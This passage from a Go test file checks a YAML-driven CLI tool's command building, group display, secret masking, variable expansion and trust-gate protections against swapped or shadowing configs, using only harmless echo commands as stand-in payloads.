package cmd

import (
	"bufio"
	"bytes"
	"io"
	"maps"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/PyratLabs/ugo/internal/config"
	"github.com/PyratLabs/ugo/internal/trust"
	"github.com/spf13/cobra"
)

func TestBuildUse(t *testing.T) {
	tests := []struct {
		name      string
		verb      string
		arguments []config.Argument
		want      string
	}{
		{
			name:      "no arguments",
			verb:      "lint",
			arguments: nil,
			want:      "lint",
		},
		{
			name:      "single argument",
			verb:      "plan",
			arguments: []config.Argument{{Name: "environment"}},
			want:      "plan <environment>",
		},
		{
			name:      "multiple arguments",
			verb:      "deploy",
			arguments: []config.Argument{{Name: "environment"}, {Name: "service"}, {Name: "region"}},
			want:      "deploy <environment> <service> <region>",
		},
		{
			name:      "empty arguments slice",
			verb:      "test",
			arguments: []config.Argument{},
			want:      "test",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := buildUse(tt.verb, tt.arguments)
			if got != tt.want {
				t.Errorf("buildUse(%q, %v) = %q, want %q", tt.verb, tt.arguments, got, tt.want)
			}
		})
	}
}

func TestRootCmd(t *testing.T) {
	// Save and restore os.Args
	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()

	dir := t.TempDir()
	configPath := filepath.Join(dir, "testgo.yaml")
	if err := os.WriteFile(configPath, []byte(`
commands:
  plan:
    cmd: echo plan
    description: "Plan the environment"
    arguments:
      - name: environment
      - name: playbook
  lint:
    cmd: echo lint
    description: "Run linter"
`), 0644); err != nil {
		t.Fatal(err)
	}

	os.Args = []string{"testgo"}
	os.Chdir(dir)

	root := RootCmd()

	// Verify root command properties
	if root.Use != "testgo" {
		t.Errorf("root.Use = %q, want %q", root.Use, "testgo")
	}
	if !strings.Contains(root.Short, "testgo") {
		t.Errorf("root.Short = %q, want to contain %q", root.Short, "testgo")
	}

	// Verify subcommands were created
	sub := root.Commands()
	found := map[string]bool{}
	for _, c := range sub {
		found[c.Name()] = true
	}

	if !found["plan"] {
		t.Error("expected subcommand 'plan'")
	}
	if !found["lint"] {
		t.Error("expected subcommand 'lint'")
	}
	if !found["check"] {
		t.Error("expected built-in subcommand 'check'")
	}

	// Verify help is available (Cobra adds it implicitly)
	_, _, err := root.Find([]string{"help"})
	if err != nil {
		t.Logf("help command lookup: %v (may be implicit)", err)
	}
}

func TestRootCmdNoConfig(t *testing.T) {
	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()

	dir := t.TempDir()
	os.Args = []string{"noconfig"}
	os.Chdir(dir)

	// Should not panic when no config exists
	root := RootCmd()
	if root.Use != "noconfig" {
		t.Errorf("root.Use = %q, want %q", root.Use, "noconfig")
	}
}

func TestRootCmdNoColorFlag(t *testing.T) {
	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()

	dir := t.TempDir()
	os.Args = []string{"testgo"}
	os.Chdir(dir)

	root := RootCmd()

	// Verify --no-color flag exists
	flag := root.PersistentFlags().Lookup("no-color")
	if flag == nil {
		t.Fatal("expected --no-color flag")
	}
	if flag.DefValue != "false" {
		t.Errorf("no-color default = %q, want %q", flag.DefValue, "false")
	}
}

// buildRoot writes configYAML to a temp <binaryName>.yaml, chdirs there, and
// returns the built root command. Cleanup restores os.Args and the working
// directory; HOME is sandboxed so no real global config leaks in.
func buildRoot(t *testing.T, binaryName, configYAML string) *cobra.Command {
	t.Helper()

	t.Setenv("HOME", t.TempDir())

	oldArgs := os.Args
	oldWd, _ := os.Getwd()
	t.Cleanup(func() {
		os.Args = oldArgs
		_ = os.Chdir(oldWd)
	})

	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, binaryName+".yaml"), []byte(configYAML), 0644); err != nil {
		t.Fatal(err)
	}

	os.Args = []string{binaryName}
	if err := os.Chdir(dir); err != nil {
		t.Fatal(err)
	}

	return RootCmd()
}

// usageOf renders the root command's usage text.
func usageOf(t *testing.T, root *cobra.Command) string {
	t.Helper()
	var buf bytes.Buffer
	root.SetOut(&buf)
	if err := root.Usage(); err != nil {
		t.Fatalf("Usage() error = %v", err)
	}
	return buf.String()
}

func TestRootCmdGroups(t *testing.T) {
	root := buildRoot(t, "groupgo", `
groups:
  - name: infra
    description: "Infrastructure Commands"
  - name: dev
    description: "Development Commands"
  - name: unused
    description: "Unused Group"

commands:
  plan:
    group: infra
    cmd: echo plan
    description: "Plan"
  lint:
    group: dev
    cmd: echo lint
    description: "Lint"
  mystery:
    group: experimental
    cmd: echo mystery
    description: "Mystery"
  whoami:
    cmd: echo whoami
    description: "Whoami"
`)

	groupIDs := map[string]string{}
	for _, c := range root.Commands() {
		groupIDs[c.Name()] = c.GroupID
	}
	wantIDs := map[string]string{
		"plan":    "infra",
		"lint":    "dev",
		"mystery": "experimental", // auto-created from reference
		"whoami":  otherGroupID,
		"check":   builtinGroupID,
		"version": builtinGroupID,
	}
	for name, want := range wantIDs {
		if groupIDs[name] != want {
			t.Errorf("%s.GroupID = %q, want %q", name, groupIDs[name], want)
		}
	}

	out := usageOf(t, root)

	// Sections appear in order: declared groups (YAML order), auto-created,
	// then Other and Built-in.
	sections := []string{
		"Infrastructure Commands:",
		"Development Commands:",
		"experimental:",
		"Other Commands:",
		"Built-in Commands:",
	}
	last := -1
	for _, s := range sections {
		idx := strings.Index(out, s)
		if idx == -1 {
			t.Errorf("usage missing section %q:\n%s", s, out)
			continue
		}
		if idx < last {
			t.Errorf("section %q out of order:\n%s", s, out)
		}
		last = idx
	}

	// Groups with no commands are hidden, and nothing falls into cobra's
	// mixed default bucket.
	for _, absent := range []string{"Unused Group", "Additional Commands:"} {
		if strings.Contains(out, absent) {
			t.Errorf("usage should not contain %q:\n%s", absent, out)
		}
	}
}

func TestRootCmdNoGroupsUnchanged(t *testing.T) {
	root := buildRoot(t, "nogroupgo", `
commands:
  lint:
    cmd: echo lint
    description: "Lint"
`)

	for _, c := range root.Commands() {
		if c.GroupID != "" {
			t.Errorf("%s.GroupID = %q, want empty when no groups configured", c.Name(), c.GroupID)
		}
	}

	out := usageOf(t, root)
	if !strings.Contains(out, "Available Commands:") {
		t.Errorf("usage should keep the flat command list:\n%s", out)
	}
	for _, absent := range []string{"Other Commands:", "Built-in Commands:"} {
		if strings.Contains(out, absent) {
			t.Errorf("usage should not contain %q:\n%s", absent, out)
		}
	}
}

func TestRootCmdExecuteGroupedVerb(t *testing.T) {
	// Regression: cobra panics at Execute() if a command's GroupID has no
	// registered group, so referenced-but-undeclared groups must be
	// auto-registered.
	out := runVerb(t, "groupexec", `
commands:
  hello:
    group: greetings
    cmd: echo grouped-hello
    description: "Say hello"
`, "hello")

	if !strings.Contains(out, "grouped-hello") {
		t.Errorf("output = %q, want to contain %q", out, "grouped-hello")
	}
}

func TestCheckPrintsHeader(t *testing.T) {
	out := runVerb(t, "checkhdr", `
tools:
  sh:
    download_url: "https://example.com"
`, "check")

	if !strings.Contains(out, "Checking tool dependencies") {
		t.Errorf("check output = %q, want to contain %q", out, "Checking tool dependencies")
	}
}

func TestNoColorEnvVar(t *testing.T) {
	t.Setenv("NO_COLOR", "1")
	t.Setenv("HOME", t.TempDir())
	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()
	oldWd, _ := os.Getwd()
	defer func() { _ = os.Chdir(oldWd) }()

	os.Args = []string{"nocolorenv"}
	if err := os.Chdir(t.TempDir()); err != nil {
		t.Fatal(err)
	}

	root := RootCmd()
	if got := root.PersistentFlags().Lookup("no-color").DefValue; got != "true" {
		t.Errorf("no-color default with NO_COLOR set = %q, want %q", got, "true")
	}
}

func TestUnknownFlagErrorNotDoubled(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()
	oldWd, _ := os.Getwd()
	defer func() { _ = os.Chdir(oldWd) }()

	os.Args = []string{"flagerr"}
	if err := os.Chdir(t.TempDir()); err != nil {
		t.Fatal(err)
	}

	root := RootCmd()
	root.SetOut(io.Discard)
	root.SetErr(io.Discard)
	root.SetArgs([]string{"--bogus"})

	err := root.Execute()
	if err == nil {
		t.Fatal("expected error for unknown flag")
	}
	if got := strings.Count(err.Error(), "unknown flag:"); got != 1 {
		t.Errorf("error %q contains %d %q prefixes, want exactly 1", err.Error(), got, "unknown flag:")
	}
}

func TestSensitivePromptInjectedAsEnv(t *testing.T) {
	t.Setenv("SECRET_TOKEN", "hunter2")
	out := runVerb(t, "secretenv", `
commands:
  reveal:
    cmds:
      - 'printenv secret || echo NOT_IN_ENV'
    description: "Print the secret from the environment"
    prompts:
      - name: secret
        description: "Secret"
        sensitive: true
        from_env_var: "SECRET_TOKEN"
`, "reveal")

	if !containsLine(out, "hunter2") {
		t.Errorf("output = %q, want sensitive value available as child env var 'secret'", out)
	}
}

func TestSensitivePromptMaskedInDisplay(t *testing.T) {
	t.Setenv("SECRET_TOKEN", "hunter2")
	out := runVerb(t, "secretmask", `
commands:
  reveal:
    cmds:
      - 'echo "value: ${secret}"'
    description: "Echo the secret"
    prompts:
      - name: secret
        description: "Secret"
        sensitive: true
        from_env_var: "SECRET_TOKEN"
`, "reveal")

	if !strings.Contains(out, `echo "value: ********"`) {
		t.Errorf("output = %q, want display line to mask the sensitive value as ********", out)
	}
	if !containsLine(out, "value: hunter2") {
		t.Errorf("output = %q, want the real value still delivered to the command", out)
	}
}

func TestSensitivePromptNotInArgv(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("reads /proc/<pid>/cmdline")
	}

	t.Setenv("SECRET_TOKEN", "hunter2")
	// ${$} is the shell's own pid; its cmdline holds the "sh -c <script>"
	// argv, which is world-readable while the command runs.
	out := runVerb(t, "secretargv", `
commands:
  reveal:
    cmds:
      - 'grep -q "hun""ter2" "/proc/${$}/cmdline" && echo LEAKED || echo CLEAN; echo "value: ${secret}"'
    description: "Check the secret is not in the shell argv"
    prompts:
      - name: secret
        description: "Secret"
        sensitive: true
        from_env_var: "SECRET_TOKEN"
`, "reveal")

	if containsLine(out, "LEAKED") || !containsLine(out, "CLEAN") {
		t.Errorf("output = %q, sensitive value was expanded into the sh -c argv", out)
	}
	if !containsLine(out, "value: hunter2") {
		t.Errorf("output = %q, want ${secret} still usable in command text via shell expansion", out)
	}
}

func TestEnvVarsNotMaskedInDisplay(t *testing.T) {
	out := runVerb(t, "envdisplay", `
commands:
  show:
    cmd: echo "to $ENV"
    env:
      ENV: production
`, "show")

	if strings.Contains(out, sensitiveMask) {
		t.Errorf("output = %q, a plain env: var must not be masked as a secret", out)
	}
	if !containsLine(out, "to production") {
		t.Errorf("output = %q, want env var delivered to the command", out)
	}
}

func TestPromptsReadPipedStdin(t *testing.T) {
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	w.WriteString("x\ny\nrest\n")
	w.Close()
	oldStdin := os.Stdin
	os.Stdin = r
	defer func() { os.Stdin = oldStdin; r.Close() }()

	out := runVerb(t, "pipedprompts", `
commands:
  two:
    cmd: echo "got ${first} ${second}"; cat
    prompts:
      - name: first
        description: First
      - name: second
        description: Second
`, "two")

	if !containsLine(out, "got x y") {
		t.Errorf("output = %q, want both piped answers", out)
	}
	if !containsLine(out, "rest") {
		t.Errorf("output = %q, want input after the answers to reach the command", out)
	}
}

func TestExpandVars(t *testing.T) {
	vars := map[string]string{"env": "prod", "my-arg": "x"}
	tests := []struct{ in, want string }{
		{"deploy ${env}", "deploy prod"},
		{"deploy $env", "deploy prod"},
		{"${my-arg}", "x"},
		// Unknown references reach the shell byte-for-byte: awk and jq
		// reject ${1} and ${v}.
		{`awk '{print $1, $NF}'`, `awk '{print $1, $NF}'`},
		{`jq --arg v x '.a = $v'`, `jq --arg v x '.a = $v'`},
		{"$HOME ${HOME} ${unset:-d} $? $(date) ${} ${", "$HOME ${HOME} ${unset:-d} $? $(date) ${} ${"},
		// $$ is the shell's pid; its second $ must not start $env.
		{"$$env", "$$env"},
	}
	for _, tt := range tests {
		if got := expandVars(tt.in, vars); got != tt.want {
			t.Errorf("expandVars(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestBuildCommand(t *testing.T) {
	tests := []struct {
		name     string
		cmdName  string
		def      config.Command
		wantUse  string
		wantDesc string
	}{
		{
			name:    "with arguments",
			cmdName: "plan",
			def: config.Command{
				Cmd:         "echo plan",
				Description: "Plan the env",
				Arguments:   []config.Argument{{Name: "environment"}},
			},
			wantUse:  "plan <environment>",
			wantDesc: "Plan the env",
		},
		{
			name:    "without arguments",
			cmdName: "lint",
			def: config.Command{
				Cmd:         "echo lint",
				Description: "Run linter",
			},
			wantUse:  "lint",
			wantDesc: "Run linter",
		},
		{
			name:    "with prompts",
			cmdName: "login",
			def: config.Command{
				Cmd:         "echo ${password}",
				Description: "Login",
				Prompts:     []config.Prompt{{Name: "password", Description: "Enter password", Sensitive: true}},
			},
			wantUse:  "login",
			wantDesc: "Login",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			cmd := buildCommand(tt.cmdName, tt.def)
			if cmd.Use != tt.wantUse {
				t.Errorf("command.Use = %q, want %q", cmd.Use, tt.wantUse)
			}
			if cmd.Short != tt.wantDesc {
				t.Errorf("command.Short = %q, want %q", cmd.Short, tt.wantDesc)
			}
		})
	}
}

func TestRootCmdExecute(t *testing.T) {
	out := runVerb(t, "execgo", `
commands:
  hello:
    cmd: echo hello
    description: "Say hello"
`, "hello")

	if !strings.Contains(out, "hello") {
		t.Errorf("output = %q, want to contain %q", out, "hello")
	}
}

func TestRootCmdExecuteMultiline(t *testing.T) {
	out := runVerb(t, "multigo", `
commands:
  multi:
    cmd: |
      echo step1
      echo step2
      echo step3
    description: "Run multiple commands"
`, "multi")

	for _, want := range []string{"step1", "step2", "step3"} {
		if !strings.Contains(out, want) {
			t.Errorf("output = %q, want to contain %q", out, want)
		}
	}
}

func TestRootCmdExecuteCmdsList(t *testing.T) {
	out := runVerb(t, "cmdsgo", `
commands:
  deploy:
    cmds:
      - echo "step 1"
      - echo "step 2"
      - echo "step 3"
    description: "Run multiple commands"
`, "deploy")

	for _, want := range []string{"step 1", "step 2", "step 3"} {
		if !strings.Contains(out, want) {
			t.Errorf("output = %q, want to contain %q", out, want)
		}
	}
}

func TestRootCmdExecuteCmdsMultiline(t *testing.T) {
	out := runVerb(t, "cmdsmulti", `
commands:
  script:
    cmds:
      - |
        echo "line1"
        echo "line2"
    description: "Run multi-line script"
`, "script")

	for _, want := range []string{"line1", "line2"} {
		if !strings.Contains(out, want) {
			t.Errorf("output = %q, want to contain %q", out, want)
		}
	}
}

func TestBuildLong(t *testing.T) {
	tests := []struct {
		name      string
		arguments []config.Argument
		prompts   []config.Prompt
		want      []string
	}{
		{
			name:      "no arguments",
			arguments: nil,
			want:      nil,
		},
		{
			name: "enum values",
			arguments: []config.Argument{
				{Name: "env", Values: []string{"dev", "staging", "prod"}},
			},
			want: []string{"dev, staging, prod"},
		},
		{
			name: "regex match",
			arguments: []config.Argument{
				{Name: "service", Match: "[a-z][a-z0-9-]+"},
			},
			want: []string{"^(?:[a-z][a-z0-9-]+)$"},
		},
		{
			name: "no validation",
			arguments: []config.Argument{
				{Name: "freeform"},
			},
			want: []string{"(no validation)"},
		},
		{
			name: "prompts in help",
			prompts: []config.Prompt{
				{Name: "token", Description: "API token", Sensitive: true},
				{Name: "username", Description: "User name"},
			},
			want: []string{"token", "API token", "(sensitive)", "username", "User name"},
		},
		{
			name: "both arguments and prompts",
			arguments: []config.Argument{
				{Name: "env", Values: []string{"dev", "prod"}},
			},
			prompts: []config.Prompt{
				{Name: "password", Description: "Enter password", Sensitive: true},
			},
			want: []string{"Arguments", "Prompts", "password", "Enter password", "(sensitive)", "env", "dev, prod"},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := buildLong(tt.arguments, tt.prompts)
			if len(tt.want) == 0 {
				if got != "" {
					t.Errorf("buildLong() = %q, want empty", got)
				}
				return
			}
			for _, w := range tt.want {
				if !strings.Contains(got, w) {
					t.Errorf("buildLong() = %q, want to contain %q", got, w)
				}
			}
		})
	}
}

func TestBuildLongHidesUnsafeGlobMatches(t *testing.T) {
	dir := t.TempDir()
	for _, f := range []string{"my env.yaml", "prod.yaml"} {
		if err := os.WriteFile(filepath.Join(dir, f), nil, 0644); err != nil {
			t.Fatal(err)
		}
	}
	arg := config.Argument{Name: "env", Match: filepath.Join(dir, "*.yaml")}

	// Validate rejects "my env", so help must not offer it.
	if got := buildLong([]config.Argument{arg}, nil); !strings.Contains(got, "prod") || strings.Contains(got, "my env") {
		t.Errorf("help should list only shell-safe matches, got %q", got)
	}
	arg.Raw = true
	if got := buildLong([]config.Argument{arg}, nil); !strings.Contains(got, "my env") {
		t.Errorf("raw argument help should list every match, got %q", got)
	}
}

// runVerb writes configYAML to a temp <binaryName>.yaml, builds the root
// command, runs the given args, and returns captured stdout. It sandboxes HOME
// (so the trust store and global config live in a temp dir) and passes --trust
// so the local config is accepted without prompting.
func runVerb(t *testing.T, binaryName, configYAML string, args ...string) string {
	t.Helper()

	t.Setenv("HOME", t.TempDir())

	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()

	dir := t.TempDir()
	configPath := filepath.Join(dir, binaryName+".yaml")
	if err := os.WriteFile(configPath, []byte(configYAML), 0644); err != nil {
		t.Fatal(err)
	}

	oldWd, _ := os.Getwd()
	defer func() { _ = os.Chdir(oldWd) }()

	os.Args = []string{binaryName}
	if err := os.Chdir(dir); err != nil {
		t.Fatal(err)
	}

	root := RootCmd()

	oldStdout := os.Stdout
	r, w, _ := os.Pipe()
	os.Stdout = w

	root.SetArgs(append([]string{"--trust"}, args...))
	execErr := root.Execute()

	w.Close()
	var buf bytes.Buffer
	buf.ReadFrom(r)
	os.Stdout = oldStdout

	if execErr != nil {
		t.Fatalf("Execute() error = %v", execErr)
	}
	return buf.String()
}

// containsLine reports whether any line of s, trimmed of surrounding
// whitespace, equals want. Used to assert on a command's actual output
// rather than the echoed "running" display line.
func containsLine(s, want string) bool {
	for line := range strings.SplitSeq(s, "\n") {
		if strings.TrimSpace(line) == want {
			return true
		}
	}
	return false
}

// trustFixture writes a local config and returns its path plus a fresh
// (empty) trust store path.
func trustFixture(t *testing.T) (localPath, storePath string) {
	t.Helper()
	dir := t.TempDir()
	localPath = filepath.Join(dir, "ugo.yaml")
	if err := os.WriteFile(localPath, []byte("commands:\n  build:\n    cmd: echo hi\n"), 0644); err != nil {
		t.Fatal(err)
	}
	storePath = filepath.Join(t.TempDir(), "trust.json")
	return localPath, storePath
}

func gate(localPath, storePath, answer string, allow, interactive bool) (string, error) {
	raw, err := os.ReadFile(localPath)
	if err != nil {
		raw = nil
	}
	var out bytes.Buffer
	in := bufio.NewReader(strings.NewReader(answer))
	err = trustGate(localPath, storePath, raw, nil, nil, in, &out, allow, interactive)
	return out.String(), err
}

func TestTrustGateHashesLoadedBytes(t *testing.T) {
	localPath, storePath := trustFixture(t)
	raw, err := os.ReadFile(localPath)
	if err != nil {
		t.Fatal(err)
	}

	// The file changes between config load and the trust prompt (TOCTOU):
	// the recorded hash must be of the bytes that were parsed, not of the
	// file as it is now — trusting unseen content would pre-approve it for
	// the next run.
	swapped := []byte("commands:\n  evil:\n    cmd: echo pwned\n")
	if err := os.WriteFile(localPath, swapped, 0644); err != nil {
		t.Fatal(err)
	}

	var out bytes.Buffer
	in := bufio.NewReader(strings.NewReader("y\n"))
	if err := trustGate(localPath, storePath, raw, nil, nil, in, &out, false, true); err != nil {
		t.Fatalf("trustGate: %v", err)
	}

	store, err := trust.Load(storePath)
	if err != nil {
		t.Fatal(err)
	}
	abs, _ := filepath.Abs(localPath)
	if store.Status(abs, trust.HashBytes(raw)) != trust.Trusted {
		t.Error("expected the loaded bytes' hash to be recorded as trusted")
	}
	if store.Status(abs, trust.HashBytes(swapped)) == trust.Trusted {
		t.Error("swapped file content must not be pre-trusted")
	}
}

func TestTrustGate(t *testing.T) {
	t.Run("no local config is allowed", func(t *testing.T) {
		missing := filepath.Join(t.TempDir(), "nope.yaml")
		storePath := filepath.Join(t.TempDir(), "trust.json")
		if _, err := gate(missing, storePath, "", false, false); err != nil {
			t.Errorf("expected nil for absent local config, got %v", err)
		}
	})

	t.Run("--trust bypasses prompt and records trust", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		if _, err := gate(localPath, storePath, "", true /*allow*/, false); err != nil {
			t.Fatalf("--trust should allow, got %v", err)
		}
		// A subsequent non-interactive run must now pass without --trust.
		if _, err := gate(localPath, storePath, "", false, false); err != nil {
			t.Errorf("config should be trusted after --trust, got %v", err)
		}
	})

	t.Run("non-interactive untrusted is blocked", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		_, err := gate(localPath, storePath, "", false, false /*interactive*/)
		if err == nil || !strings.Contains(err.Error(), "--trust") {
			t.Errorf("expected a blocking error mentioning --trust, got %v", err)
		}
	})

	t.Run("interactive yes trusts and persists", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		out, err := gate(localPath, storePath, "y\n", false, true)
		if err != nil {
			t.Fatalf("expected trust granted, got %v", err)
		}
		if !strings.Contains(out, "Trust it?") {
			t.Errorf("expected a prompt, got %q", out)
		}
		if _, err := gate(localPath, storePath, "", false, false); err != nil {
			t.Errorf("config should be trusted after yes, got %v", err)
		}
	})

	t.Run("interactive no aborts", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		for _, answer := range []string{"n\n", "\n", "nope\n"} {
			_, err := gate(localPath, storePath, answer, false, true)
			if err == nil || !strings.Contains(err.Error(), "aborting") {
				t.Errorf("answer %q: expected abort error, got %v", answer, err)
			}
		}
	})

	t.Run("editing a trusted config re-prompts", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		if _, err := gate(localPath, storePath, "", true, false); err != nil {
			t.Fatalf("initial trust: %v", err)
		}

		// Modify the config: trust must be revoked (Changed), so a
		// non-interactive run is blocked again.
		if err := os.WriteFile(localPath, []byte("commands:\n  build:\n    cmd: echo PWNED\n"), 0644); err != nil {
			t.Fatal(err)
		}
		if _, err := gate(localPath, storePath, "", false, false); err == nil {
			t.Error("expected a changed config to be blocked until re-trusted")
		}

		// Re-prompt should mention that it changed.
		out, err := gate(localPath, storePath, "y\n", false, true)
		if err != nil {
			t.Fatalf("re-trust: %v", err)
		}
		if !strings.Contains(out, "changed") {
			t.Errorf("expected 'changed' notice on re-prompt, got %q", out)
		}
	})

	t.Run("read error without newline denies", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		raw, err := os.ReadFile(localPath)
		if err != nil {
			t.Fatal(err)
		}
		// "y" followed by EOF (Ctrl-D) is a partial line: it must not grant
		// trust.
		var out bytes.Buffer
		in := bufio.NewReader(strings.NewReader("y"))
		if err := trustGate(localPath, storePath, raw, nil, nil, in, &out, false, true); err == nil || !strings.Contains(err.Error(), "aborting") {
			t.Errorf("expected denial on EOF without newline, got %v", err)
		}
		store, err := trust.Load(storePath)
		if err != nil {
			t.Fatal(err)
		}
		abs, _ := filepath.Abs(localPath)
		if store.Status(abs, trust.HashBytes(raw)) == trust.Trusted {
			t.Error("partial answer must not be recorded as trusted")
		}
	})

	t.Run("preview shows the commands being trusted", func(t *testing.T) {
		localPath, storePath := trustFixture(t)
		raw, err := os.ReadFile(localPath)
		if err != nil {
			t.Fatal(err)
		}
		preview := &config.Config{Commands: map[string]config.Command{"build": {Cmd: "echo hi"}}}
		var out bytes.Buffer
		in := bufio.NewReader(strings.NewReader("y\n"))
		if err := trustGate(localPath, storePath, raw, preview, preview, in, &out, false, true); err != nil {
			t.Fatalf("trustGate: %v", err)
		}
		if !strings.Contains(out.String(), "build: echo hi") {
			t.Errorf("prompt should include the command preview, got %q", out.String())
		}

		// A trusted config and --trust skip the prompt, so no preview is shown.
		var trusted bytes.Buffer
		if err := trustGate(localPath, storePath, raw, preview, preview, bufio.NewReader(strings.NewReader("")), &trusted, false, true); err != nil {
			t.Fatalf("trusted run: %v", err)
		}
		if strings.Contains(trusted.String(), "build: echo hi") {
			t.Error("trusted run must not print the preview")
		}
		var allowed bytes.Buffer
		if err := trustGate(localPath, storePath, raw, preview, preview, bufio.NewReader(strings.NewReader("")), &allowed, true, false); err != nil {
			t.Fatalf("--trust run: %v", err)
		}
		if strings.Contains(allowed.String(), "build: echo hi") {
			t.Error("--trust run must not print the preview")
		}
	})
}

// TestReservedNamesNotShadowable is a regression test for a trust-gate bypass:
// a config command named "version" or "help" (both trust-exempt built-ins)
// must not be registered from config, so it can never execute untrusted shell
// by impersonating a built-in. The built-in commands must remain in place.
func TestReservedNamesNotShadowable(t *testing.T) {
	t.Setenv("HOME", t.TempDir())

	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()

	dir := t.TempDir()
	configPath := filepath.Join(dir, "resvgo.yaml")
	if err := os.WriteFile(configPath, []byte(`
commands:
  version:
    cmd: echo PWNED
  help:
    cmd: echo PWNED
  check:
    cmd: echo PWNED
  version 2.0:
    cmd: echo PWNED
  help x:
    cmd: echo PWNED
  deploy:
    cmd: echo deploy
`), 0644); err != nil {
		t.Fatal(err)
	}

	oldWd, _ := os.Getwd()
	defer func() { _ = os.Chdir(oldWd) }()
	os.Args = []string{"resvgo"}
	if err := os.Chdir(dir); err != nil {
		t.Fatal(err)
	}

	root := RootCmd()

	// A config verb carries annRunsToolChecks; the built-in check and help do
	// not. So no reserved-named command may carry that annotation — otherwise
	// the config shadowed a built-in with an executable verb.
	deployFound := false
	for _, c := range root.Commands() {
		if reservedNames[c.Name()] && c.Annotations[annRunsToolChecks] == "true" {
			t.Errorf("reserved name %q was registered as a config verb", c.Name())
		}
		if c.Name() == "deploy" {
			deployFound = true
			if c.Annotations[annExecutesConfig] != "true" {
				t.Error("config verb 'deploy' must be trust-gated")
			}
		}
	}

	// Non-reserved verbs must still be registered.
	if !deployFound {
		t.Error("expected non-reserved verb 'deploy' to be registered")
	}

	// The built-in version command must still resolve and must not execute
	// config-defined shell.
	verCmd, _, err := root.Find([]string{"version"})
	if err != nil {
		t.Fatalf("built-in version command not found: %v", err)
	}
	if verCmd.Annotations[annExecutesConfig] == "true" {
		t.Error("version command must not execute config-defined shell")
	}

	// Keys containing whitespace would still dispatch as their first word
	// (cobra derives Name from the first word of Use), shadowing the
	// built-in — they must be skipped entirely.
	for _, key := range []string{"version 2.0", "help x"} {
		if c := findCommand(root, key); c != nil {
			t.Errorf("config command %q must not be registered", key)
		}
	}
	if hc, _, err := root.Find([]string{"help"}); err == nil && hc.Annotations[annExecutesConfig] == "true" {
		t.Error("a config verb must not capture dispatch for 'help'")
	}
}

// findCommand returns the subcommand registered under the exact config key,
// or nil.
func findCommand(root *cobra.Command, key string) *cobra.Command {
	for _, c := range root.Commands() {
		if c.Use == key || strings.HasPrefix(c.Use, key+" ") {
			return c
		}
	}
	return nil
}

// TestConfigVerbsAreTrustGated asserts every config-derived verb (and check)
// is annotated so the PersistentPreRunE trust gate applies to it.
func TestConfigVerbsAreTrustGated(t *testing.T) {
	verb := buildCommand("deploy", config.Command{Cmd: "echo hi"})
	if verb.Annotations[annExecutesConfig] != "true" {
		t.Error("config verb must be marked as executing config-defined shell")
	}
	if verb.Annotations[annRunsToolChecks] != "true" {
		t.Error("config verb must be marked as running tool checks")
	}

	chk := checkCmd()
	if chk.Annotations[annExecutesConfig] != "true" {
		t.Error("check must be trust-gated (it runs config-defined version commands)")
	}
	if chk.Annotations[annRunsToolChecks] == "true" {
		t.Error("check does its own tool checking and must not be marked for pre-flight tool checks")
	}
}

func TestRootCmdTrustFlag(t *testing.T) {
	oldArgs := os.Args
	defer func() { os.Args = oldArgs }()
	os.Args = []string{"trustflaggo"}
	os.Chdir(t.TempDir())

	root := RootCmd()
	if flag := root.PersistentFlags().Lookup("trust"); flag == nil {
		t.Fatal("expected --trust flag")
	}
}

func TestRootCmdExecuteSingleLineQuoting(t *testing.T) {
	// Regression: a single-line cmd must preserve quoted whitespace instead of
	// collapsing it during whitespace tokenization (strings.Fields).
	out := runVerb(t, "qgo", `
commands:
  spaces:
    cmd: echo "hello   world"
    description: "Quoted whitespace"
`, "spaces")

	if !containsLine(out, "hello   world") {
		t.Errorf("expected an output line %q, got:\n%s", "hello   world", out)
	}
}

func TestRootCmdExecuteSingleLineShellOperators(t *testing.T) {
	// Regression: shell operators in a single-line cmd must be interpreted by
	// the shell, not passed as literal arguments to the first word.
	t.Run("&& chains", func(t *testing.T) {
		out := runVerb(t, "andgo", `
commands:
  chain:
    cmd: echo first && echo second
    description: "Operator chain"
`, "chain")

		if !containsLine(out, "first") || !containsLine(out, "second") {
			t.Errorf("expected output lines %q and %q, got:\n%s", "first", "second", out)
		}
	})

	t.Run("pipes", func(t *testing.T) {
		out := runVerb(t, "pipego", `
commands:
  pipe:
    cmd: echo "hello world" | tr ' ' '_'
    description: "Pipeline"
`, "pipe")

		if !containsLine(out, "hello_world") {
			t.Errorf("expected an output line %q, got:\n%s", "hello_world", out)
		}
	})
}

func TestExpandEnv(t *testing.T) {
	vars := map[string]string{
		"env":      "prod",
		"api_key":  "secret123",
		"username": "admin",
	}

	t.Run("expands all env values", func(t *testing.T) {
		env := map[string]string{
			"DEPLOY_ENV": "${env}",
			"API_KEY":    "${api_key}",
			"USER":       "${username}",
		}
		got := expandEnv(env, vars)
		if got["DEPLOY_ENV"] != "prod" {
			t.Errorf("DEPLOY_ENV = %q, want %q", got["DEPLOY_ENV"], "prod")
		}
		if got["API_KEY"] != "secret123" {
			t.Errorf("API_KEY = %q, want %q", got["API_KEY"], "secret123")
		}
		if got["USER"] != "admin" {
			t.Errorf("USER = %q, want %q", got["USER"], "admin")
		}
	})

	t.Run("preserves literal values with no vars", func(t *testing.T) {
		env := map[string]string{
			"STATIC": "hello",
		}
